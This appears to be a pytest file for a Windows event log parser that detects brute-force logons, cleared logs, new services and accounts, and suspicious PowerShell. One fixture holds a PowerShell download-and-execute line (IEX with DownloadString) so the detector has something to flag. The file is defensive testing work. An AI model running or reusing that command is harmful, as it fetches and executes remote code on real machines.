"""Tests for the Windows event log parser. All events here are made up."""
import json

import pytest

from logai.parsers import windows_parser as wp

NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def _xml_event(eid, time, data=None, channel="Security", provider="Microsoft-Windows-Security-Auditing",
               level=0, keywords="0x8020000000000000", record=1, computer="ws01.example.local"):
    data_xml = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in (data or {}).items())
    return (
        f'<Event xmlns="{NS}"><System><Provider Name="{provider}"/><EventID>{eid}</EventID>'
        f"<Level>{level}</Level><Keywords>{keywords}</Keywords>"
        f'<TimeCreated SystemTime="{time}"/><EventRecordID>{record}</EventRecordID>'
        f'<Execution ProcessID="4" ThreadID="8"/><Channel>{channel}</Channel><Computer>{computer}</Computer>'
        f"<Security/></System><EventData>{data_xml}</EventData></Event>"
    )


def _failed(i, ip="203.0.113.7", user="alice"):
    return _xml_event(4625, f"2026-12-20T10:00:{i:02d}.1234567Z",
                      {"TargetUserName": user, "IpAddress": ip, "LogonType": "3"},
                      keywords="0x8010000000000000", record=100 + i)


def test_xml_failed_logon_is_normalised():
    events = list(map(wp.normalise, wp.read_xml(_failed(1))))
    assert len(events) == 1
    e = events[0]
    assert e["event_id"] == 4625
    assert e["severity"] == "WARN"  # audit failure
    assert e["user"] == "alice" and e["source_ip"] == "203.0.113.7"
    assert e["logon_type"] == "network"
    assert e["attack"] == ["T1110"]
    assert e["timestamp"].year == 2026 and e["timestamp"].tzinfo is not None


def test_brute_force_and_success_after_failures():
    xml = "".join(_failed(i) for i in range(6))
    xml += _xml_event(4624, "2026-12-20T10:01:00Z",
                      {"TargetUserName": "alice", "IpAddress": "203.0.113.7", "LogonType": "10"}, record=200)
    report = wp.parse_windows_logs_text(xml)
    kinds = [d["type"] for d in report["detections"]]
    assert "brute_force" in kinds
    assert "success_after_failures" in kinds
    assert report["logon_summary"]["failed"] == 6
    assert report["logon_summary"]["success:remote_interactive"] == 1


def test_failures_below_threshold_raise_no_alert():
    report = wp.parse_windows_logs_text("".join(_failed(i) for i in range(4)))
    assert not [d for d in report["detections"] if d["type"] == "brute_force"]


def test_failures_spread_over_time_raise_no_alert():
    xml = "".join(
        _xml_event(4625, f"2026-12-20T{10 + i:02d}:00:00Z", {"TargetUserName": "bob", "IpAddress": "198.51.100.2"},
                   keywords="0x8010000000000000", record=i)
        for i in range(6)
    )
    report = wp.parse_windows_logs_text(xml)
    assert not [d for d in report["detections"] if d["type"] == "brute_force"]


def test_single_event_rules():
    xml = "".join([
        _xml_event(1102, "2026-12-20T11:00:00Z", provider="Microsoft-Windows-Eventlog", record=1),
        _xml_event(7045, "2026-12-20T11:01:00Z", {"ServiceName": "updsvc", "ImagePath": "C:\\x.exe"},
                   channel="System", provider="Service Control Manager", level=4, record=2),
        _xml_event(4720, "2026-12-20T11:02:00Z", {"TargetUserName": "backdoor"}, record=3),
        _xml_event(4732, "2026-12-20T11:03:00Z",
                   {"MemberSid": "S-1-5-21-1-2-3-1001", "TargetUserName": "Administrators", "TargetSid": "S-1-5-32-544"},
                   record=4),
        _xml_event(4732, "2026-12-20T11:04:00Z",
                   {"MemberSid": "S-1-5-21-1-2-3-1002", "TargetUserName": "Print Operators", "TargetSid": "S-1-5-32-550"},
                   record=5),
        _xml_event(4104, "2026-12-20T11:05:00Z",
                   {"ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://x')"},
                   channel="Microsoft-Windows-PowerShell/Operational", provider="Microsoft-Windows-PowerShell",
                   level=5, record=6),
    ])
    kinds = [d["type"] for d in wp.parse_windows_logs_text(xml)["detections"]]
    assert kinds.count("log_cleared") == 1
    assert "service_installed" in kinds
    assert "account_created" in kinds
    assert kinds.count("privileged_group_add") == 1  # Print Operators is not flagged
    assert "suspicious_powershell" in kinds


def test_wevtutil_style_xml_with_declaration_and_bom():
    text = "\ufeff<?xml version=\"1.0\" encoding=\"utf-8\"?>" + _failed(1) + _failed(2)
    assert wp.is_windows_log("security.xml", text.encode("utf-8"))
    assert wp.parse_windows_logs_text(text)["summary"]["total_lines"] == 2


def test_jsonl_from_collector_and_powershell_51_dates():
    lines = [
        {"TimeCreated": "/Date(1797768000000)/", "Id": 4625, "ProviderName": "Microsoft-Windows-Security-Auditing",
         "LogName": "Security", "LevelDisplayName": "Information", "KeywordsDisplayNames": ["Audit Failure"],
         "MachineName": "ws01", "RecordId": 7, "EventData": {"TargetUserName": "carol", "IpAddress": "192.0.2.9"}},
        {"TimeCreated": "2026-12-20T09:00:00.0000000+00:00", "Id": 6008, "ProviderName": "EventLog",
         "LogName": "System", "Level": 2, "MachineName": "ws01", "RecordId": 8, "Message": "Unexpected shutdown."},
    ]
    blob = "\n".join(json.dumps(x) for x in lines).encode("utf-8")
    assert wp.is_windows_log("ws01_windows_events.jsonl", blob)
    report = wp.parse_windows_logs_from_bytes([{"content": blob, "filename": "ws01_windows_events.jsonl"}])
    sev = dict(report["severity_counts"])
    assert sev == {"WARN": 1, "ERROR": 1}
    assert report["summary"]["channels"] == {"Security": 1, "System": 1}
    assert report["kernel_events"][0]["event_id"] == 6008  # System errors shown in the system panel
    assert report["lines"][0]["timestamp"].year == 2026


def test_event_viewer_csv():
    csv_text = (
        "Level,Date and Time,Source,Event ID,Task Category\n"
        "Error,12/20/2026 9:15:02 AM,Service Control Manager,7000,None,The Foo service failed to start.\n"
        "Information,12/20/2026 9:16:00 AM,Microsoft-Windows-Winlogon,7001,(1101),User Logon Notification\n"
    )
    assert wp.is_windows_log("system.csv", csv_text.encode())
    report = wp.parse_windows_logs_text(csv_text)
    assert report["summary"]["total_lines"] == 2
    assert dict(report["severity_counts"]) == {"ERROR": 1, "INFO": 1}
    assert report["lines"][0]["message"].startswith("The Foo service")


def test_plain_syslog_is_not_taken_for_windows():
    line = b"Dec 20 10:00:00 host sshd[123]: Failed password for root from 10.0.0.1 port 22 ssh2\n"
    assert not wp.is_windows_log("auth.log", line)


def test_report_matches_os_parser_shape_and_siem_export(tmp_path):
    report = wp.parse_windows_logs_text("".join(_failed(i) for i in range(5)))
    for key in ("summary", "severity_counts", "errors_over_time", "top_services",
                "security_events", "kernel_events", "anomalies", "raw", "lines"):
        assert key in report
    for item in report["anomalies"]:  # the GUI lists these with these keys
        assert {"timestamp_raw", "service", "message"} <= set(item)
    records = wp.to_siem_records(report)
    assert sum(r["event.kind"] == "event" for r in records) == 5
    alert = [r for r in records if r["event.kind"] == "alert"][0]
    assert alert["rule.name"] == "brute_force" and alert["threat.technique.id"] == ["T1110"]
    out = tmp_path / "out.jsonl"
    assert wp.write_jsonl(records, str(out)) == len(records)
    assert json.loads(out.read_text().splitlines()[0])["event.code"] == 4625


def test_evtx_needs_optional_package():
    try:
        import Evtx  # noqa: F401
    except ImportError:
        with pytest.raises(RuntimeError, match="python-evtx"):
            wp.read_windows_events(wp.EVTX_MAGIC + b"\x00" * 100, "x.evtx")
